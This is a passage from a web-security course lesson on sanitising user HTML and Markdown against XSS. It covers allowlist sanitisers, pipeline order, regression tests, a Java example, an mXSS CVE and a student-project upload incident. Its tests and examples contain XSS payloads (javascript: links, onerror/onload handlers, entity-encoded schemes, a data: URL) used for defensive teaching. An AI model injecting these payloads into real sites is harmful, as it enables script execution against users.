  const cleanHtml = safeMarkdownPipeline(s.md);
  insertPost.run(s.author, s.md, cleanHtml, 'allowlist-v1');
}

console.log('=== DEMO 3A: LUU MARKDOWN GOC + HTML DA LAM SACH TRONG SQLITE ===');
for (const row of listPosts.all()) {
  console.log(&#96;&#92;n[Post #&#36;{row.id} - &#36;{row.author}] (policy: &#36;{row.sanitizer_version})&#96;);
  console.log(&#96;  Raw MD (cho Edit) : &#36;{row.body_md}&#96;);
  console.log(&#96;  Clean HTML (View) : &#36;{row.body_html_clean}&#96;);
}

<span class="tok-comment">// TRAP: expanding a shortcode into live HTML AFTER sanitisation!</span>
function brokenPostSanitizeShortcode(userInput) {
  const sanitized = sanitizeHtmlAllowlist(userInput);
  return sanitized.replace(/&#92;[LINK:([^|&#92;]]+)&#92;|([^&#92;]]+)&#92;]/g, '&lt;a href="$1"&gt;$2&lt;/a&gt;');
}

function fixedPreSanitizeShortcode(userInput) {
  <span class="tok-comment">// RIGHT: expand shortcodes BEFORE sanitisation so the allowlist inspects the final HTML</span>
  const expanded = String(userInput).replace(/&#92;[LINK:([^|&#92;]]+)&#92;|([^&#92;]]+)&#92;]/g, '&lt;a href="$1"&gt;$2&lt;/a&gt;');
  return sanitizeHtmlAllowlist(expanded);
}

const postSanitizeAttack = 'Tai lieu mat: [LINK:javascript:fetch("/api/me")|Bam xem ngay]';
const postSanitizeLegit = 'Tai lieu chuan: [LINK:https://owasp.org/Top10/2025/|OWASP 2025]';

console.log('&#92;n=== DEMO 3B: BAY XU LY CHUOI SAU KHI SANITISE (RE-INTRODUCING XSS) ===');
console.log(&#96;  Attack input        : &#36;{postSanitizeAttack}&#96;);
console.log(&#96;  Sau sanitise (SAI)  : &#36;{brokenPostSanitizeShortcode(postSanitizeAttack)}&#96;);
console.log(&#96;  Truoc sanitise (OK) : &#36;{fixedPreSanitizeShortcode(postSanitizeAttack)}&#96;);
console.log(&#96;  Legit input         : &#36;{postSanitizeLegit}&#96;);
console.log(&#96;  Truoc sanitise (OK) : &#36;{fixedPreSanitizeShortcode(postSanitizeLegit)}&#96;);</code></pre>

<div class="out">=== DEMO 3A: LUU MARKDOWN GOC + HTML DA LAM SACH TRONG SQLITE ===

[Post #1 - minh@fpt.edu.vn] (policy: allowlist-v1)
  Raw MD (cho Edit) : Nhom minh cap nhat **tien do tuan 4** tai [Repo SWP391](https://github.com/org/labflow).
  Clean HTML (View) : &lt;p&gt;Nhom minh cap nhat &lt;strong&gt;tien do tuan 4&lt;/strong&gt; tai &lt;a href=&quot;https://github.com/org/labflow&quot; rel="noopener noreferrer ugc nofollow"&gt;Repo SWP391&lt;/a&gt;.&lt;/p&gt;

[Post #2 - mallory@fpt.edu.vn] (policy: allowlist-v1)
  Raw MD (cho Edit) : Xem [diem danh](javascript:fetch('/api/admin')) &lt;img src=x onerror="alert(1)"&gt;
  Clean HTML (View) : &lt;p&gt;Xem &lt;a&gt;diem danh&lt;/a&gt; &lt;/p&gt;

=== DEMO 3B: BAY XU LY CHUOI SAU KHI SANITISE (RE-INTRODUCING XSS) ===
  Attack input        : Tai lieu mat: [LINK:javascript:fetch("/api/me")|Bam xem ngay]
  Sau sanitise (SAI)  : Tai lieu mat: &lt;a href="javascript:fetch(&amp;quot;/api/me&amp;quot;)"&gt;Bam xem ngay&lt;/a&gt;
  Truoc sanitise (OK) : Tai lieu mat: &lt;a&gt;Bam xem ngay&lt;/a&gt;
  Legit input         : Tai lieu chuan: [LINK:https://owasp.org/Top10/2025/|OWASP 2025]
  Truoc sanitise (OK) : Tai lieu chuan: &lt;a href="https://owasp.org/Top10/2025/" rel="noopener noreferrer ugc nofollow"&gt;OWASP 2025&lt;/a&gt;</div>

<h4>Demo 4: Lock down your sanitiser with automated regression tests</h4>
<p>Every security fix needs a regression test so a teammate cannot accidentally loosen <code>ALLOWED_TAGS</code> or break URL validation three sprints later. Run <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// 04-test-hoi-quy-sanitize.mjs</span>
<span class="tok-comment">// Automated regression tests using Node&#39;s built-in node:test runner.</span>
<span class="tok-comment">// Run: node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { safeMarkdownPipeline, sanitizeHtmlAllowlist, safeHref } from './02-bo-lam-sach-allowlist.mjs';

test('1. Giu nguyen dinh dang Markdown hop le va link https', () =&gt; {
  const html = safeMarkdownPipeline('Chao **ban** *moi*, dung &#96;npm test&#96; tai [OWASP](https://owasp.org/).');
  assert.equal(
    html,
    '&lt;p&gt;Chao &lt;strong&gt;ban&lt;/strong&gt; &lt;em&gt;moi&lt;/em&gt;, dung &lt;code&gt;npm test&lt;/code&gt; tai &lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;OWASP&lt;/a&gt;.&lt;/p&gt;',
  );
});

test('2. Cat bo the &lt;script&gt; va bien the long &lt;scr&lt;script&gt;ipt&gt;', () =&gt; {
  const html1 = sanitizeHtmlAllowlist('Truoc&lt;script&gt;alert(1)&lt;/script&gt;Sau');
  const html2 = sanitizeHtmlAllowlist('&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;');
  assert.doesNotMatch(html1, /&lt;script/i);
  assert.doesNotMatch(html1, /alert&#92;(1&#92;)/);
  assert.doesNotMatch(html2, /&lt;script/i);
});

test('3. Loai bo event handler va the cam (img, svg, iframe)', () =&gt; {
  const dirty = '&lt;p onclick="evil()"&gt;Hi&lt;/p&gt;&lt;img src=x onerror="evil()"&gt;&lt;svg onload="evil()"&gt;x&lt;/svg&gt;&lt;iframe src="https://evil.example"&gt;&lt;/iframe&gt;';
  const clean = sanitizeHtmlAllowlist(dirty);
  assert.equal(clean, '&lt;p&gt;Hi&lt;/p&gt;');
});

test('4. Chan javascript:, HTML entity, data:, // va /&#92; trong href', () =&gt; {
  const badUrls = [
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    '&amp;#106;avascript:alert(1)',
    'java&amp;#x09;script:alert(1)',
    'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
    '//evil.example/phish',
    '/&#92;&#92;evil.example/phish',
  ];
  for (const u of badUrls) {
    assert.equal(safeHref(u), null, &#96;Phai chan URL nguy hiem: &#36;{u}&#96;);
  }
  const mdOut = safeMarkdownPipeline('[Bam vao day](javascript:alert(1))');
  assert.equal(mdOut, '&lt;p&gt;&lt;a&gt;Bam vao day&lt;/a&gt;&lt;/p&gt;');
});

test('5. Chong DOM Clobbering: xoa thuoc tinh id va name tren the nguoi dung', () =&gt; {
  const clean = sanitizeHtmlAllowlist('&lt;a id="config" name="defaultUrl" href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt;');
  assert.equal(clean, '&lt;a href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt;');
  assert.doesNotMatch(clean, /&#92;b(id|name)=/i);
});

test('6. Tu dong gan rel="noopener noreferrer ugc nofollow" cho lien ket ngoai hop le', () =&gt; {
  const clean = sanitizeHtmlAllowlist('&lt;a href=&quot;https://example.com/docs&quot; target="_blank"&gt;Docs&lt;/a&gt;');
  assert.equal(clean, '&lt;a href=&quot;https://example.com/docs&quot; rel="noopener noreferrer ugc nofollow"&gt;Docs&lt;/a&gt;');
});</code></pre>

<div class="out">✔ 1. Giu nguyen dinh dang Markdown hop le va link https (1.259416ms)
✔ 2. Cat bo the &lt;script&gt; va bien the long &lt;scr&lt;script&gt;ipt&gt; (0.189875ms)
✔ 3. Loai bo event handler va the cam (img, svg, iframe) (0.078208ms)
✔ 4. Chan javascript:, HTML entity, data:, // va /&#92; trong href (0.1825ms)
✔ 5. Chong DOM Clobbering: xoa thuoc tinh id va name tren the nguoi dung (0.109875ms)
✔ 6. Tu dong gan rel="noopener noreferrer ugc nofollow" cho lien ket ngoai hop le (0.066333ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 62.710958</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Having two divergent sanitisation policies (frontend vs. backend) or modifying HTML after sanitisation.</strong> Just like duplicating password validation rules across two codebases causes drift, putting one allowlist on the frontend and a looser (or different) allowlist on the backend leads to surprise bypasses when a mobile app or direct API call skips the frontend, or broken formatting when the backend strips tags the editor advertised. Define one shared policy in the backend (and mirror it strictly on the client if you also render live previews), and treat sanitised HTML as immutable.</p></div>

<h3>6. In Spring Boot / Java: OWASP Java HTML Sanitizer and CommonMark</h3>
<p>If your team builds backend services in Spring Boot (see <a href="/courses/spring-boot">Spring Boot</a>), the exact same principles apply. First, a quick refresher on two Java idioms used below: <code>@Service</code> marks a Spring-managed singleton class injected into controllers, and the <strong>Builder pattern</strong> (<code>new HtmlPolicyBuilder()...toFactory()</code>) chains configuration methods to produce an immutable, thread-safe <code>PolicyFactory</code> you construct once and reuse across requests.</p>
<p>In Java, the two widely trusted libraries are <strong>OWASP Java HTML Sanitizer</strong> (fast, streaming, built specifically for XSS defence by OWASP) and <strong>Jsoup</strong> (<code>Jsoup.clean(html, Safelist.basic())</code>). For Markdown (with <code>commonmark-java</code> or <code>flexmark-java</code>), always render Markdown to HTML first and then run the result through <code>PolicyFactory.sanitize()</code> (illustrative Java code — does not run inside this Node.js workspace; follows the same Markdown → HTML → Allowlist pipeline as Demo 2):</p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot service (does not run here; same allowlist pipeline as Demo 2)</span>
import org.commonmark.node.Node;
import org.commonmark.parser.Parser;
import org.commonmark.renderer.html.HtmlRenderer;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;
import org.springframework.stereotype.Service;

@Service
public class MarkdownSanitizerService {

    private final Parser markdownParser = Parser.builder().build();
    private final HtmlRenderer htmlRenderer = HtmlRenderer.builder()
            .escapeHtml(true)       <span class="tok-comment">// disable raw HTML inside Markdown</span>
            .sanitizeUrls(true)     <span class="tok-comment">// pass 1: CommonMark drops obvious bad schemes before emitting HTML</span>
            .build();

    <span class="tok-comment">// Immutable, thread-safe allowlist policy built once at startup</span>
    private final PolicyFactory htmlPolicy = new HtmlPolicyBuilder()
            .allowElements("p", "br", "strong", "em", "code", "pre", "ul", "ol", "li", "blockquote", "h3", "a")
            .allowUrlProtocols("http", "https", "mailto") <span class="tok-comment">// pass 2: authoritative HTML URL allowlist</span>
            .allowAttributes("href").onElements("a")
            .requireRelNofollowOnLinks() <span class="tok-comment">// adds rel="nofollow" ONLY (not noopener/noreferrer/ugc)</span>
            .toFactory();

    public String renderAndSanitize(String userMarkdown) {
        Node document = markdownParser.parse(userMarkdown == null ? "" : userMarkdown);
        String rawHtml = htmlRenderer.render(document);
        return htmlPolicy.sanitize(rawHtml);
    }
}</code></pre>

<p><em>Two subtle notes on the Java snippet above:</em> (1) <code>requireRelNofollowOnLinks()</code> adds <code>rel="nofollow"</code> <strong>only</strong> — it does <strong>not</strong> add <code>noopener</code>, <code>noreferrer</code>, or <code>ugc</code>; if you also allow <code>target="_blank"</code> or want <code>rel="noopener noreferrer ugc nofollow"</code>, attach a custom <code>ElementPolicy</code> on <code>&lt;a&gt;</code>; (2) URL checking runs in <strong>two layers on purpose</strong> — <code>sanitizeUrls(true)</code> strips dangerous links early inside the Markdown renderer, while <code>htmlPolicy.allowUrlProtocols(...)</code> acts as the final authoritative gate over the rendered HTML in case any Markdown extension emits an unexpected <code>href</code>.</p>

<h3>7. The attacker&#39;s view: how sanitisers are tested, real incidents, and student-project lessons</h3>
<p><strong>How attackers and pentesters probe HTML/Markdown fields:</strong> whenever a feature accepts rich text or Markdown, testers fire a structured checklist instead of a lone <code>&lt;script&gt;alert(1)&lt;/script&gt;</code>: (1) nested tags (<code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>), (2) non-script event handlers (<code>&lt;img src=x onerror=...&gt;</code>, <code>&lt;details open ontoggle=...&gt;</code>), (3) entity-encoded and mixed-case URL schemes in both HTML and Markdown links (<code>[x](&amp;#106;avascript:alert(1))</code>), (4) foreign-content mXSS probes (<code>&lt;math&gt;</code>, <code>&lt;svg&gt;</code>, <code>&lt;noscript&gt;</code>), and (5) DOM Clobbering probes (<code>&lt;a id="config" href="..."&gt;</code>). In engineering pipelines, teams pair manual probing in Burp Suite / OWASP ZAP with static analysis rules in <strong>Semgrep</strong> or <strong>CodeQL</strong> (covered in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) to flag any <code>dangerouslySetInnerHTML</code> or Markdown renderer missing sanitisation.</p>

<ul>
  <li><strong>Real incident — DOMPurify mXSS bypass (<code>CVE-2020-26870</code>, patched in v2.0.17 around September 2020; CVE published afterwards):</strong> security researcher Michał Bentkowski (Securitum, in his original write-up <em>"Mutation XSS via namespace confusion"</em>) discovered a Mutation XSS flaw affecting DOMPurify versions prior to <code>2.0.17</code>. By nesting <code>&lt;form&gt;</code>, <code>&lt;math&gt;</code>, <code>&lt;mtext&gt;</code>, <code>&lt;mglyph&gt;</code>, and <code>&lt;style&gt;</code> elements to exploit <strong>namespace confusion</strong> (conflicting parsing rules between the HTML and MathML namespaces), the browser&#39;s HTML5 parser mutated the DOM tree during re-parsing and popped an executable payload out past DOMPurify before Cure53 released patch <code>2.0.17</code>. <strong>Lesson:</strong> even the best sanitiser in the world is software maintained against evolving browser parsers. Keep it updated automatically (see <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>) and always pair it with Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</li>
</ul>

<div class="note-ct"><strong>Real lessons from a student production project:</strong>
  <p>1. <strong>Uploaded SVG/HTML files = Stored XSS that your HTML sanitiser CANNOT catch (14/11/2026):</strong> quick definitions before reading this incident — a <strong>presigned URL</strong> is a short-lived signed upload link that lets the client send a file directly to object storage (such as Cloudflare <strong>R2</strong> or a local <strong>MinIO lab</strong> test server, into a storage container called a <strong>bucket</strong>), while <strong>Content-Type</strong> is the HTTP header telling the browser how to interpret that file (all covered in detail in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>). During a security review of a real student-built production backend (reproduced on a local MinIO lab, with no sign of production exploitation), two presigned upload routes signed whatever <code>Content-Type</code> the client claimed without running the central type check — allowing users to upload raw HTML, SVG, and JS files to the shared media bucket. <strong>Why this matters directly for this lesson:</strong> an uploaded <code>.svg</code> (which is XML that can embed <code>&lt;script&gt;</code> and <code>onload</code> handlers) or <code>.html</code> file served verbatim with <code>image/svg+xml</code> / <code>text/html</code> is <strong>Stored XSS</strong>, and <strong>DOMPurify / <code>sanitize-html</code> on your text fields cannot save you</strong> because the uploaded file bypasses your HTML sanitiser completely! The team fixed it via <code>safePresignContentType()</code>, downgrading HTML/SVG/JS/XML to <code>application/octet-stream</code> before signing so browsers download rather than execute them (see <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</p>
  <p>2. <strong>Analogy from a real rule-drift bug (15/11/2026) — why FE/BE sanitisation allowlists must never diverge:</strong> as an analogy from the same project, a mobile registration form accepted 8-character passwords while the backend enforced 12 characters with mixed classes because two separate validation copies drifted apart. In HTML sanitisation, the exact same mistake happens when a frontend editor runs a strict DOMPurify allowlist (forbidding <code>&lt;svg&gt;</code> or <code>&lt;iframe&gt;</code>) while the backend <code>sanitize-html</code> config is looser (or forgotten): an attacker simply skips the UI and sends a crafted payload straight to <code>POST /api/comments</code> with <code>curl</code>. Centralise one authoritative sanitisation policy on the server and lock it with CI tests.</p>
</div>

<h3>8. Right fix vs. fixes that look safe — but are NOT enough</h3>

<table>
  <thead>
    <tr>
      <th>Common "looks safe" fix (NOT enough)</th>
      <th>Why it fails in practice</th>
      <th>Right fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Regex stripping <code>&lt;script&gt;</code> tags</td>
      <td>Bypassed by nested tags, <code>&lt;img onerror&gt;</code>, <code>&lt;svg onload&gt;</code>, and entity-encoded <code>javascript:</code> links.</td>
      <td>Use an HTML parser + strict allowlist library (<strong>DOMPurify</strong> or <strong>sanitize-html</strong>).</td>
    </tr>
    <tr>
      <td>Sanitise Markdown first, then render Markdown to HTML</td>
      <td><code>[click](javascript:alert(1))</code> looks like plain text before rendering and turns into XSS afterwards.</td>
      <td>Always render Markdown to HTML <strong>first</strong>, then sanitise the final HTML (or use <code>react-markdown</code> safely).</td>
    </tr>
    <tr>
      <td>Disable raw HTML in Markdown, ignore link protocols</td>
      <td>Pure Markdown syntax <code>[text](javascript:...)</code> and <code>data:text/html</code> still execute without raw HTML.</td>
      <td>Enforce a URL protocol allowlist (<code>https:</code>, <code>http:</code>, <code>mailto:</code>, and safe <code>/path</code> rejecting <code>//</code> and <code>/&#92;</code>).</td>
    </tr>
    <tr>
      <td>Enable <code>ADD_TAGS: ['svg', 'math', 'style', 'iframe']</code> in DOMPurify</td>
      <td>Expands the attack surface for mXSS, CSS data exfiltration, and clickjacking/phishing frames.</td>
      <td>Allow only the minimal formatting tags the feature actually needs; reject <code>svg</code>/<code>math</code>/<code>iframe</code>/<code>style</code> unless isolated in a sandboxed origin.</td>
    </tr>
    <tr>
      <td>Run regex mention/link highlighters <em>after</em> sanitising HTML</td>
      <td>Re-introduces raw HTML attributes or dangerous <code>href</code> values after the guard already left (Demo 3B).</td>
      <td>Perform all markup transforms <strong>before</strong> sanitisation (or inside sanitiser hooks); never mutate sanitised HTML strings.</td>
    </tr>
    <tr>
      <td>Allow arbitrary <code>id</code> and <code>name</code> attributes</td>
      <td>Enables DOM Clobbering of <code>window.*</code> / <code>document.*</code> globals used by frontend scripts.</td>
      <td>Strip <code>id</code>/<code>name</code>, or prefix user IDs with <code>user-content-</code> / enable <code>SANITIZE_NAMED_PROPS: true</code>.</td>
    </tr>
    <tr>
      <td>Rely on a sanitiser alone, never upgrade it, no CSP</td>
      <td>A newly discovered mXSS bypass (like <code>CVE-2020-26870</code>) gives attackers direct script execution.</td>
      <td>Keep DOMPurify / <code>sanitize-html</code> updated via Dependabot/Renovate and enforce CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</td>
    </tr>
  </tbody>
</table>

<h3>9. How engineering teams do this at work</h3>
<ul>
  <li><strong>One shared sanitisation module with named profiles:</strong> teams do not let every developer call <code>DOMPurify.sanitize()</code> with ad-hoc options. They expose one module (e.g. <code>lib/sanitize.ts</code>) with explicit profiles — <code>sanitizeComment()</code> (strict: bold, italic, code, links), <code>sanitizeArticle()</code> (adds headings, tables, safe images), and <code>stripAllHtml()</code> (plain text only) — so code reviewers immediately spot if someone loosens the central policy.</li>
  <li><strong>Automated guardrails in CI:</strong> ESLint / Semgrep rules flag every occurrence of <code>dangerouslySetInnerHTML</code>, <code>innerHTML</code>, or <code>marked()</code> that does not pass through the approved wrapper. A unit-test suite (just like Demo 4) asserts that every historical XSS, entity-encoded URL, and DOM Clobbering payload stays blocked on every PR.</li>
  <li><strong>Automatic dependency updates + CSP safety net:</strong> Dependabot or Renovate opens PRs whenever Cure53 or ApostropheCMS publishes a security release (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>). Meanwhile, the server sends a strict Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>) and <code>HttpOnly</code> session cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>) so even a zero-day sanitiser bug cannot trivially execute inline script.</li>
</ul>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">2.1</span><div class="lz-nbody"><div class="lz-ntitle">Three kinds of XSS &amp; output encoding</div><div class="lz-nsub">Always the default for plain text — see <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.2</span><div class="lz-nbody"><div class="lz-ntitle">XSS in React &amp; Next.js</div><div class="lz-nsub">Why <code>dangerouslySetInnerHTML</code> and dynamic <code>href</code> need explicit protection — see <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.3</span><div class="lz-nbody"><div class="lz-ntitle">Sanitising HTML &amp; Markdown (you are here)</div><div class="lz-nsub">Allowlist parsing with DOMPurify &amp; <code>sanitize-html</code>, safe Markdown pipelines, mXSS &amp; DOM Clobbering.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.4</span><div class="lz-nbody"><div class="lz-ntitle">Content Security Policy (CSP)</div><div class="lz-nsub">Second line of defence (nonce, Trusted Types) if a sanitiser is ever bypassed — next in <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">+</span><div class="lz-nbody"><div class="lz-ntitle">Related courses &amp; chapters</div><div class="lz-nsub">Safe SVG/HTML file uploads (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>), dependency patching (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>), <a href="/courses/react">React</a>, <a href="/courses/nextjs">Next.js</a>, and <a href="/courses/spring-boot">Spring Boot</a>.</div></div></div>
</div>

<h3>10. What interviewers will ask</h3>
<ol>
  <li><strong>"When do you use output encoding versus HTML sanitisation?"</strong><br>
  <em>Concise answer:</em> Use context-aware output encoding for every plain-text field (names, search queries, JSON values) so markup never executes at all. Reach for HTML sanitisation (DOMPurify / <code>sanitize-html</code> with a strict allowlist) <strong>only</strong> when the product genuinely requires users to submit formatted HTML or Markdown.</li>
  <li><strong>"Why is stripping <code>&lt;script&gt;</code> tags with a regex not enough to prevent XSS?"</strong><br>
  <em>Concise answer:</em> Because HTML is not a regular language and browsers execute JavaScript far beyond <code>&lt;script&gt;</code> — via event handlers (<code>&lt;img onerror&gt;</code>, <code>&lt;svg onload&gt;</code>), nested tags that reassemble after one pass, HTML-entity-encoded <code>javascript:</code> URLs, and forgiving HTML5 parser rules. You need a real HTML parser backed by an allowlist.</li>
  <li><strong>"Our app accepts user Markdown, not HTML. Do we still need an HTML sanitiser, and in what order?"</strong><br>
  <em>Concise answer:</em> Yes. Standard Markdown permits raw inline HTML by design, and pure Markdown link syntax supports <code>[click](javascript:...)</code> without a single angle bracket. Always render Markdown to HTML <strong>first</strong>, then sanitise the resulting HTML (or use <code>react-markdown</code> without <code>rehype-raw</code> and with strict URL protocol filtering).</li>
  <li><strong>"What is Mutation XSS (mXSS), and why does DOMPurify still need updates and CSP?"</strong><br>
  <em>Concise answer:</em> mXSS happens when HTML that looks benign during sanitisation mutates into executable markup when re-parsed by the browser&#39;s HTML5 parser (for example around <code>&lt;math&gt;</code>, <code>&lt;svg&gt;</code>, or <code>&lt;noscript&gt;</code>, as in <code>CVE-2020-26870</code>). Keeping the sanitiser updated, never editing HTML strings after sanitisation, and adding CSP provide defence in depth.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</code> and confirm all 5 payloads bypass the regex filter and wrong-order Markdown pipeline (<code>5/5 payload vuot qua bo loc</code>).</li>
    <li>Run <code>node chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</code> and <code>node chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</code>. Compare how Demo 2 keeps valid Markdown formatting while stripping all 5 attacks, and inspect Demo 3B to see how post-sanitise shortcode replacement re-introduces <code>javascript:</code>.</li>
    <li>Run the regression suite: <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> and confirm 6/6 tests pass.</li>
    <li>Open <code>chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> and add a <strong>7th test</strong> verifying two extra cases against <code>sanitizeHtmlAllowlist</code> and <code>safeMarkdownPipeline</code>: (a) <code>&lt;details open ontoggle="alert(1)"&gt;secret&lt;/details&gt;</code> is stripped cleanly, and (b) a Markdown link <code>[Preview](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)</code> loses its <code>href</code> attribute while keeping the visible label <code>Preview</code>.</li>
  </ol>
  <p><strong>Done when:</strong> running <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> prints <code>tests 7</code>, <code>pass 7</code>, and <code>fail 0</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">HTML Sanitisation</span><span class="v">Parsing untrusted HTML into a tree, keeping only allowlisted tags, attributes, and URL schemes, and discarding everything executable.</span></div>
  <div class="kv"><span class="k">Allowlist (Whitelist)</span><span class="v">Security policy that defines only what is explicitly permitted and rejects everything else by default — far stronger than a blocklist.</span></div>
  <div class="kv"><span class="k">DOMPurify</span><span class="v">Audited HTML sanitiser by Cure53 built on the browser&#39;s native HTML5 DOM parser (or <code>jsdom</code> on Node.js) — the strongest choice when high-assurance mXSS defence is needed.</span></div>
  <div class="kv"><span class="k">sanitize-html</span><span class="v">Fast server-side Node.js HTML sanitiser using <code>htmlparser2</code> with granular per-tag rules; keep its tag allowlist minimal (no <code>svg</code>/<code>math</code>/<code>style</code>/<code>noscript</code>/<code>textarea</code>) because <code>htmlparser2</code> is not a browser-identical DOM parser.</span></div>
  <div class="kv"><span class="k">Mutation XSS (mXSS)</span><span class="v">An attack where seemingly safe HTML changes structure during browser re-parsing (e.g. via <code>innerHTML</code>) and becomes executable JavaScript.</span></div>
  <div class="kv"><span class="k">DOM Clobbering</span><span class="v">Injecting HTML elements with <code>id</code> or <code>name</code> attributes to overwrite or mimic JavaScript globals on <code>window</code> or <code>document</code>.</span></div>
  <div class="kv"><span class="k">Pipeline Order</span><span class="v">The mandatory sequence for user Markdown: render Markdown to HTML first, then sanitise the final HTML — never the reverse.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Use context-aware output encoding for plain text; use <strong>HTML sanitisation</strong> only when users genuinely need rich-text or Markdown formatting.</li>
  <li>Never write regex blocklists to strip <code>&lt;script&gt;</code> — nested tags, event handlers, HTML entities, and forgiving HTML5 browser parsing defeat them every time.</li>
  <li>In Node.js/React/Next.js, standardise on <strong>DOMPurify</strong> (browser/DOM-first, strongest mXSS defence) or <strong>sanitize-html</strong> (fast server-side policy engine), locked down to the minimal tag/attribute/URL allowlist.</li>
  <li>"We only accept Markdown" is not XSS protection: render Markdown to HTML <strong>first</strong>, then sanitise the final HTML — and never run string replacements on HTML <em>after</em> sanitisation.</li>
  <li>Strip <code>id</code> and <code>name</code> (or namespace them) to prevent <strong>DOM Clobbering</strong>, and avoid allowing <code>svg</code>, <code>math</code>, <code>style</code>, <code>noscript</code>, or <code>iframe</code> unless strictly isolated.</li>
  <li>Keep your sanitiser updated against mXSS bugs like <code>CVE-2020-26870</code>, write regression tests in CI, and pair sanitisation with Content Security Policy in the next lesson.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Official OWASP guidance on when to encode vs. sanitise HTML, safe URL schemes, and DOMPurify usage.</span></span>
</a>
<a class="link-card" href="https://github.com/cure53/DOMPurify" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">DOMPurify — Official Cure53 Repository &amp; Security Docs</span><span class="lc-sub">Configuration flags, hooks, Trusted Types integration, and security release notes for DOMPurify.</span></span>
</a>
<a class="link-card" href="https://github.com/apostrophecms/sanitize-html" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">sanitize-html — Official Server-Side Node.js Documentation</span><span class="lc-sub">Full reference for allowedTags, allowedAttributes, allowedSchemes, and transformTags on Node.js backends.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 2.4 — Content Security Policy (CSP)</span><span class="lc-sub">Add a browser-enforced second line of defence (nonces, hashes, Trusted Types) in case a sanitiser or template ever slips.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Related course: Next.js — The React Framework</span><span class="lc-sub">Optional deep dive into Server Components, Client Components, and rendering user content cleanly in Next.js.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.3 · Cross-site scripting (XSS)</span>
<h2>Khi người dùng được phép viết định dạng, thoát ký tự thôi chưa đủ — bạn phải phân tích cây và làm sạch theo danh sách trắng</h2>
